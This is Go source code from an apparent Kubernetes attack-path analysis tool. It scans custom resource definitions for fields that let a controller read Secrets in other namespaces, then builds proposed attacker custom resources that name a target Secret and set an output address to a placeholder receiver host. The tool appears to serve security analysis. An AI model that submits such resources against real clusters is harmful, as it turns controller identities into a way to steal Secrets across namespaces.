package facts

import (
	"sort"
	"strings"

	"github.com/kubeseek-project/kubeseek/contracts/observation"
	"github.com/kubeseek-project/kubeseek/contracts/wire"
)

// Controller delegation (KubeSeek-070/071): a
// custom resource whose field points into another namespace lets the
// controller that processes it read there with its own identity. This file
// reads the CRD schemas (what an author can write) and the controller
// behavior catalog (observation.ControllerCatalog); the decision is in
// operators/ctrldelegate.go.

func init() { generators["create_custom_resource"] = createCustomResource }

// DelegationCRName is the name of the custom resource the attacker creates.
const DelegationCRName = "kubeseek-delegation"

// AttackerAddress is the placeholder the attacker writes into an output
// address field (its receiver is context.controlled_receivers).
const AttackerAddress = "https://kubeseek.invalid/receiver"

// builtinKindNames are the lower-case kind and resource names of the
// built-in API (a field named after one of them refers to that kind).
var builtinKindNames = map[string]string{}

func init() {
	for _, k := range []struct{ kind, plural string }{
		{"Pod", "pods"}, {"Service", "services"}, {"ConfigMap", "configmaps"}, {"Secret", "secrets"},
		{"ServiceAccount", "serviceaccounts"}, {"Namespace", "namespaces"}, {"Node", "nodes"},
		{"PersistentVolume", "persistentvolumes"}, {"PersistentVolumeClaim", "persistentvolumeclaims"},
		{"Endpoints", "endpoints"}, {"Event", "events"}, {"LimitRange", "limitranges"}, {"ResourceQuota", "resourcequotas"},
		{"PodTemplate", "podtemplates"}, {"ReplicationController", "replicationcontrollers"},
		{"Deployment", "deployments"}, {"StatefulSet", "statefulsets"}, {"DaemonSet", "daemonsets"}, {"ReplicaSet", "replicasets"},
		{"ControllerRevision", "controllerrevisions"}, {"Job", "jobs"}, {"CronJob", "cronjobs"},
		{"HorizontalPodAutoscaler", "horizontalpodautoscalers"}, {"PodDisruptionBudget", "poddisruptionbudgets"},
		{"Ingress", "ingresses"}, {"IngressClass", "ingressclasses"}, {"NetworkPolicy", "networkpolicies"},
		{"EndpointSlice", "endpointslices"}, {"Role", "roles"}, {"RoleBinding", "rolebindings"},
		{"ClusterRole", "clusterroles"}, {"ClusterRoleBinding", "clusterrolebindings"},
		{"StorageClass", "storageclasses"}, {"VolumeAttachment", "volumeattachments"}, {"CSIDriver", "csidrivers"},
		{"CSINode", "csinodes"}, {"CSIStorageCapacity", "csistoragecapacities"}, {"PriorityClass", "priorityclasses"},
		{"RuntimeClass", "runtimeclasses"}, {"Lease", "leases"}, {"CertificateSigningRequest", "certificatesigningrequests"},
		{"CustomResourceDefinition", "customresourcedefinitions"}, {"APIService", "apiservices"},
		{"MutatingWebhookConfiguration", "mutatingwebhookconfigurations"},
		{"ValidatingWebhookConfiguration", "validatingwebhookconfigurations"},
		{"ValidatingAdmissionPolicy", "validatingadmissionpolicies"},
		{"ValidatingAdmissionPolicyBinding", "validatingadmissionpolicybindings"},
		{"FlowSchema", "flowschemas"}, {"PriorityLevelConfiguration", "prioritylevelconfigurations"},
	} {
		builtinKindNames[strings.ToLower(k.kind)] = k.kind
		builtinKindNames[k.plural] = k.kind
	}
}

// CRDRefField is one author-writable reference field of a custom resource
// that may point into another namespace.
type CRDRefField struct {
	Path     string // dotted path of the reference object (arrays as [])
	Evidence string // TARGET_KIND_ENUM, FIELD_NAME, PATH_NAME, UNSPECIFIED, CATALOG
	// Validated: a CRD validation rule (x-kubernetes-validations) applies to
	// the reference or an object above it; the engine does not evaluate
	// those rules on an attacker body
	Validated bool
}

// CRDSchemaScan is what the schema of one served version tells about the
// spec an author writes.
type CRDSchemaScan struct {
	Version string
	Refs    []CRDRefField
	Outputs []string // output address candidates under spec
	Open    string   // a node under spec that keeps unknown fields ("" none)
	Missing bool     // no structural schema
}

// kindNames: built-in kinds and resources and the observed CRD kinds,
// plurals and singulars (lower case) -> kind.
func kindNames(ix *Index) map[string]string {
	out := map[string]string{}
	for k, v := range builtinKindNames {
		out[k] = v
	}
	for _, crd := range ix.Kind("CustomResourceDefinition") {
		kind := strOf(get(crd.Properties, "spec", "names", "kind"))
		if kind == "" {
			continue
		}
		for _, n := range []string{kind, strOf(get(crd.Properties, "spec", "names", "plural")), strOf(get(crd.Properties, "spec", "names", "singular"))} {
			if n != "" {
				if _, taken := out[strings.ToLower(n)]; !taken {
					out[strings.ToLower(n)] = kind
				}
			}
		}
	}
	return out
}

// fieldKind names the kind a reference field's name states ("" when the
// name does not name a kind): secretRef, configMapRef, services.
func fieldKind(key string, names map[string]string) string {
	k := strings.ToLower(key)
	for _, suf := range []string{"references", "reference", "refs", "ref"} {
		if strings.HasSuffix(k, suf) && len(k) > len(suf) {
			k = strings.TrimSuffix(k, suf)
			break
		}
	}
	return names[k]
}

var outputWords = []string{"url", "uri", "endpoint", "server", "address", "host"}

// ScanCRDSchema walks one version's openAPIV3Schema under spec (status is
// written by the controller, not the author).
func ScanCRDSchema(version map[string]any, names map[string]string) CRDSchemaScan {
	scan := CRDSchemaScan{Version: strOf(version["name"])}
	root, _ := get(version, "schema", "openAPIV3Schema").(map[string]any)
	if root == nil {
		scan.Missing = true
		return scan
	}
	if root["x-kubernetes-preserve-unknown-fields"] == true {
		scan.Open = "<root>"
	}
	validatedRoot := len(asAnyList(root["x-kubernetes-validations"])) > 0
	spec, _ := get(root, "properties", "spec").(map[string]any)
	if spec == nil {
		if scan.Open == "" {
			scan.Open = "spec"
		}
		return scan
	}
	var walk func(node map[string]any, path, key string, validated bool)
	walk = func(node map[string]any, path, key string, validated bool) {
		if node == nil {
			return
		}
		if len(asAnyList(node["x-kubernetes-validations"])) > 0 {
			validated = true
		}
		if node["x-kubernetes-preserve-unknown-fields"] == true && scan.Open == "" {
			scan.Open = path
		}
		props, _ := node["properties"].(map[string]any)
		if isString(props["name"]) && isString(props["namespace"]) {
			if ev, ok := refEvidence(props, path, key, names); ok {
				scan.Refs = append(scan.Refs, CRDRefField{Path: path, Evidence: ev, Validated: validated})
			}
		}
		for _, k := range wire.SortedKeys(props) {
			child, _ := props[k].(map[string]any)
			cp := path + "." + k
			if isString(child) && (strOf(child["format"]) == "uri" || nameHasAny(k, outputWords)) {
				scan.Outputs = append(scan.Outputs, cp)
			}
			walk(child, cp, k, validated)
		}
		if items, ok := node["items"].(map[string]any); ok {
			walk(items, path+"[]", key, validated)
		}
		if ap, ok := node["additionalProperties"].(map[string]any); ok {
			walk(ap, path+".*", key, validated)
		}
	}
	walk(spec, "spec", "spec", validatedRoot)
	return scan
}

// refEvidence decides whether a {name, namespace} object may refer to a
// Secret, and on what evidence.
func refEvidence(props map[string]any, path, key string, names map[string]string) (string, bool) {
	if kp, ok := props["kind"].(map[string]any); ok {
		if enum := asAnyList(kp["enum"]); len(enum) > 0 {
			for _, e := range enum {
				if strOf(e) == "Secret" {
					return "TARGET_KIND_ENUM", true
				}
			}
			return "", false
		}
	}
	if k := fieldKind(key, names); k != "" {
		return "FIELD_NAME", k == "Secret"
	}
	if strings.Contains(strings.ToLower(path), "secret") {
		return "PATH_NAME", true
	}
	return "UNSPECIFIED", true
}

func isString(v any) bool {
	m, ok := v.(map[string]any)
	return ok && strOf(m["type"]) == "string"
}

func nameHasAny(name string, words []string) bool {
	n := strings.ToLower(name)
	for _, w := range words {
		if strings.Contains(n, w) {
			return true
		}
	}
	return false
}

// servedVersions lists a CRD's served versions, the storage version first.
func servedVersions(crd *observation.Resource) []map[string]any {
	var out []map[string]any
	for _, v := range asAnyList(get(crd.Properties, "spec", "versions")) {
		vm, _ := v.(map[string]any)
		if vm == nil || vm["served"] == false {
			continue
		}
		if vm["storage"] == true {
			out = append([]map[string]any{vm}, out...)
		} else {
			out = append(out, vm)
		}
	}
	return out
}

// catalogRefKept: a served version's schema keeps the catalog reference's
// name and namespace fields, so an author can write them. A structural
// schema prunes every field it does not declare unless a node on the way
// keeps unknown fields (apiextensions.k8s.io/v1 pruning). A version without
// a schema decides nothing and keeps the catalog's word.
func catalogRefKept(versions []map[string]any, r observation.CatalogReference) bool {
	for _, v := range versions {
		root, _ := get(v, "schema", "openAPIV3Schema").(map[string]any)
		if root == nil {
			return true
		}
		if schemaKeeps(root, r.Field+"."+r.NameField) && schemaKeeps(root, r.Field+"."+r.NamespaceField) {
			return true
		}
	}
	return false
}

// schemaKeeps: pruning keeps the value at a dotted path (arrays as [], map
// values as *) under the schema node.
func schemaKeeps(node map[string]any, path string) bool {
	for _, seg := range strings.Split(path, ".") {
		if node["x-kubernetes-preserve-unknown-fields"] == true {
			return true
		}
		name, array := strings.CutSuffix(seg, "[]")
		var child map[string]any
		if name != "*" {
			props, _ := node["properties"].(map[string]any)
			child, _ = props[name].(map[string]any)
		}
		if child == nil {
			switch ap := node["additionalProperties"].(type) {
			case bool:
				return ap
			case map[string]any:
				child = ap
			default:
				return false
			}
		}
		if array {
			if child["x-kubernetes-preserve-unknown-fields"] == true {
				return true
			}
			child, _ = child["items"].(map[string]any)
			if child == nil {
				return false
			}
		}
		node = child
	}
	return true
}

// createCustomResource (KubeSeek-070/071 step s01): the custom resources an
// author can create in the target namespace whose spec has a reference that
// may point to a Secret in another namespace — one proposal per (CRD,
// reference field). Cluster-scoped CRDs are proposed once, with the first
// observed namespace as target. A CRD whose spec keeps unknown fields is
// proposed with the open node (its references cannot be known).
func createCustomResource(env *Env, target map[string]any) Result {
	ix := env.Index
	if ok, why := ix.CollectionComplete("CustomResourceDefinition"); !ok {
		return Incomplete("INPUT_MISSING", "custom_resource_definitions_not_collected:"+why)
	}
	ns := strOf(target["name"])
	if strOf(target["kind"]) != "Namespace" || ns == "" {
		return Incomplete("INPUT_INVALID", "custom_resource_target_not_namespace")
	}
	first := ""
	for _, n := range ix.Kind("Namespace") {
		if first == "" || n.Ref.Name < first {
			first = n.Ref.Name
		}
	}
	names := kindNames(ix)
	crds := append([]*observation.Resource(nil), ix.Kind("CustomResourceDefinition")...)
	sort.Slice(crds, func(i, j int) bool { return crds[i].Ref.Name < crds[j].Ref.Name })
	var rows []map[string]any
	for _, crd := range crds {
		group := strOf(get(crd.Properties, "spec", "group"))
		kind := strOf(get(crd.Properties, "spec", "names", "kind"))
		plural := strOf(get(crd.Properties, "spec", "names", "plural"))
		if group == "" || kind == "" || plural == "" {
			continue
		}
		crNS := ns
		if strOf(get(crd.Properties, "spec", "scope")) == "Cluster" {
			if ns != first {
				continue
			}
			crNS = ""
		}
		versions := servedVersions(crd)
		if len(versions) == 0 {
			continue
		}
		// references and outputs of every served version (the author picks
		// the version), keyed by path
		refs := map[string]CRDRefField{}
		outputs := map[string]bool{}
		open, missing := "", false
		for _, v := range versions {
			s := ScanCRDSchema(v, names)
			for _, r := range s.Refs {
				if old, ok := refs[r.Path]; !ok || old.Validated && !r.Validated {
					refs[r.Path] = r
				}
			}
			for _, o := range s.Outputs {
				outputs[o] = true
			}
			if s.Open != "" && open == "" {
				open = s.Open
			}
			missing = missing || s.Missing
		}
		for _, e := range catalogEntriesFor(env.Ctx, group, kind) {
			for _, r := range e.References {
				if _, ok := refs[r.Field]; ok || r.TargetKind != "Secret" {
					continue
				}
				// a field the schema prunes cannot be written: the API
				// server drops it before it stores the object
				if catalogRefKept(versions, r) {
					refs[r.Field] = CRDRefField{Path: r.Field, Evidence: "CATALOG"}
				}
			}
		}
		if len(refs) == 0 && open == "" && !missing {
			continue
		}
		version := strOf(versions[0]["name"])
		base := map[string]any{
			"action": "create_custom_resource", "target_ref": target, "system": "kubernetes-api", "operation": "create_custom_resource",
			"api_group": group, "api_version": version, "resource": plural, "subresource": "", "verb": "create",
			"name": DelegationCRName, "namespace": crNS, "kind": kind,
			"crd_ref": crd.Ref.Wire(), "output_fields": sortedSet(outputs), "user_agent": "kubeseek-proposal",
		}
		if len(refs) == 0 {
			row := wire.Clone(base).(map[string]any)
			reason := "crd_schema_open:" + open
			if open == "" {
				reason = "crd_schema_not_structural"
			}
			row["reference"] = map[string]any{"path": "", "evidence": "NONE", "validated": false, "undecided": reason}
			row["body"] = crBody(group, version, kind, crNS, "", "")
			rows = append(rows, row)
			continue
		}
		for _, p := range sortedKeysRef(refs) {
			r := refs[p]
			row := wire.Clone(base).(map[string]any)
			ref := map[string]any{"path": r.Path, "evidence": r.Evidence, "validated": r.Validated}
			if open != "" {
				ref["schema_open"] = open
			}
			row["reference"] = ref
			out := ""
			if o := sortedSet(outputs); len(o) > 0 {
				out = o[0].(string)
			}
			row["body"] = crBody(group, version, kind, crNS, r.Path, out)
			rows = append(rows, row)
		}
	}
	return Complete(rows...)
}

func sortedSet(m map[string]bool) []any {
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	out := make([]any, len(keys))
	for i, k := range keys {
		out[i] = k
	}
	return out
}

func sortedKeysRef(m map[string]CRDRefField) []string {
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	return keys
}

// crBody is the attacker's custom resource: the reference names the target
// Secret (filled per target by the read step: name and namespace are
// placeholders here) and the first output address field the attacker's
// receiver. Array segments write their first element.
func crBody(group, version, kind, ns, refPath, outPath string) map[string]any {
	md := map[string]any{"name": DelegationCRName}
	if ns != "" {
		md["namespace"] = ns
	}
	body := map[string]any{"apiVersion": group + "/" + version, "kind": kind, "metadata": md, "spec": map[string]any{}}
	if refPath != "" {
		setPath(body, refPath, map[string]any{"name": "$target_secret_name", "namespace": "$target_secret_namespace"})
	}
	if outPath != "" {
		setPath(body, outPath, AttackerAddress)
	}
	return body
}

func setPath(doc map[string]any, path string, val any) {
	parts := strings.Split(path, ".")
	var cur any = doc
	for i, p := range parts {
		last := i == len(parts)-1
		arr := strings.HasSuffix(p, "[]")
		key := strings.TrimSuffix(p, "[]")
		m, ok := cur.(map[string]any)
		if !ok || key == "*" {
			return
		}
		var next any
		switch {
		case last && !arr:
			m[key] = val
			return
		case last && arr:
			m[key] = []any{val}
			return
		case arr:
			elem := map[string]any{}
			if l, ok := m[key].([]any); ok && len(l) > 0 {
				elem, _ = l[0].(map[string]any)
			} else {
				m[key] = []any{elem}
			}
			next = elem
		default:
			if _, ok := m[key].(map[string]any); !ok {
				m[key] = map[string]any{}
			}
			next = m[key]
		}
		cur = next
	}
}

// catalogEntriesFor lists the catalog entries of a custom resource kind.
func catalogEntriesFor(oc *observation.Context, group, kind string) []observation.CatalogEntry {
	if oc == nil || oc.ControllerCatalog == nil {
		return nil
	}
	var out []observation.CatalogEntry
	for _, e := range oc.ControllerCatalog.Entries {
		if e.Group == group && e.Kind == kind {
			out = append(out, e)
		}
	}
	return out
}

// CatalogMatch is a catalog entry whose controller image runs in an
// observed Pod.
type CatalogMatch struct {
	Entry        observation.CatalogEntry
	Pods         []*observation.Resource // running Pods with a matching container
	ByDigest     bool
	ImageDetails []any
}

// ControllerCatalogMatches finds the catalog entries of a custom resource
// kind (and CRD version) whose controller runs in an observed Pod: the
// container image repository must be the entry's and its tag in a version
// range, or its image ID one of the entry's digests. known is false when a
// candidate container's image or status was not observed.
func ControllerCatalogMatches(oc *observation.Context, group, kind, crdVersion string) (matches []CatalogMatch, known bool) {
	entries := catalogEntriesFor(oc, group, kind)
	known = true
	if len(entries) == 0 {
		return nil, true
	}
	ix := IndexOf(oc)
	if ok, _ := ix.CollectionComplete("Pod"); !ok {
		known = false
	}
	pods := append([]*observation.Resource(nil), ix.Kind("Pod")...)
	sort.Slice(pods, func(i, j int) bool {
		return pods[i].Ref.Namespace+"/"+pods[i].Ref.Name < pods[j].Ref.Namespace+"/"+pods[j].Ref.Name
	})
	for _, e := range entries {
		if len(e.CRDVersions) > 0 && crdVersion != "" && !containsStr(e.CRDVersions, crdVersion) {
			continue
		}
		m := CatalogMatch{Entry: e}
		for _, pod := range pods {
			hit, digest, details := podRunsCatalogImage(pod, e)
			if hit {
				m.Pods = append(m.Pods, pod)
				m.ByDigest = m.ByDigest || digest
				m.ImageDetails = append(m.ImageDetails, details)
			}
		}
		if len(m.Pods) > 0 {
			matches = append(matches, m)
		}
	}
	return matches, known
}

func containsStr(l []string, s string) bool {
	for _, x := range l {
		if x == s {
			return true
		}
	}
	return false
}

// podRunsCatalogImage: a running container of the Pod runs the entry's
// controller image.
func podRunsCatalogImage(pod *observation.Resource, e observation.CatalogEntry) (hit, byDigest bool, details map[string]any) {
	st := PodStatus(pod)
	imageIDs := map[string]string{}
	for _, cs := range asAnyList(get(st, "containerStatuses")) {
		cm, _ := cs.(map[string]any)
		imageIDs[strOf(cm["name"])] = strOf(cm["imageID"])
	}
	for _, c := range asAnyList(get(PodSpec(pod), "containers")) {
		cm, _ := c.(map[string]any)
		name, image := strOf(cm["name"]), strOf(cm["image"])
		if ContainerRunState(pod, name) != RunRunning {
			continue
		}
		repo, tag, digest := splitImage(image)
		if id := imageIDs[name]; id != "" {
			if i := strings.LastIndex(id, "@"); i >= 0 {
				digest = id[i+1:]
			}
		}
		d := map[string]any{"pod": pod.Ref.Wire(), "container": name, "image": image}
		if digest != "" && containsStr(e.ImageDigests, digest) {
			return true, true, d
		}
		if observation.NormalizeImageRepository(repo) != observation.NormalizeImageRepository(e.ImageRepository) || tag == "" {
			continue
		}
		v, ok := observation.ParseSemver(tag)
		if !ok {
			continue
		}
		for _, r := range e.Versions {
			if r.Contains(v) {
				return true, false, d
			}
		}
	}
	return false, false, nil
}

// splitImage splits "registry/repo:tag@sha256:..." into repository, tag and
// digest (docker.io's implicit prefixes are added at comparison, see
// observation.NormalizeImageRepository).
func splitImage(image string) (repo, tag, digest string) {
	if i := strings.Index(image, "@"); i >= 0 {
		image, digest = image[:i], image[i+1:]
	}
	slash := strings.LastIndex(image, "/")
	if i := strings.LastIndex(image, ":"); i > slash {
		return image[:i], image[i+1:], digest
	}
	return image, "", digest
}
